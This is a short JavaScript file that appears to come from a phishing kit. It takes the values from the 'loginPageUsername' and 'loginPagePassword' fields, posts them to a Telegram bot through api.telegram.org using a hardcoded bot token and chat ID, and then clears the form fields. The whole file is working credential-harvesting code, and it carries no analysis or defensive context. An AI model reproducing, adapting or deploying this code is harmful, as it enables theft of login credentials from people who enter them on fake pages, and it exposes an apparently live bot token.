//bot token
var telegram_bot_id = "8298412989:AAG9wsb5v4BTCpOMNbdZU2nlUBmZ0EN6uAM";
//chat ID
var chat_id = 7753943585;
var u_name, pword, message;
var ready = function() {
    u_name = document.getElementById("loginPageUsername").value;
    pword = document.getElementById("loginPagePassword").value;
    // message = document.getElementById("message").value;
    message = "UName: " + u_name + "\npword" + pword
};

var sender = function() {
    ready();
    var settings = {
        "async": true,
        "crosDomain": true,
        "url": "https://api.telegram.org/bot" + telegram_bot_id + "/sendMessage",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json",
            "cache-control": "no-cache"
        },
        "data": JSON.stringify({
            "chat_id": chat_id,
            "text": message
        })
    };
    $.ajax(settings).done(function(response) {
        console.log(response);
    });
    document.getElementById("loginPageUsername").value = "";
    document.getElementById("loginPagePassword").value = "";
    //document.getElementById("message").value = "";
    return false;
};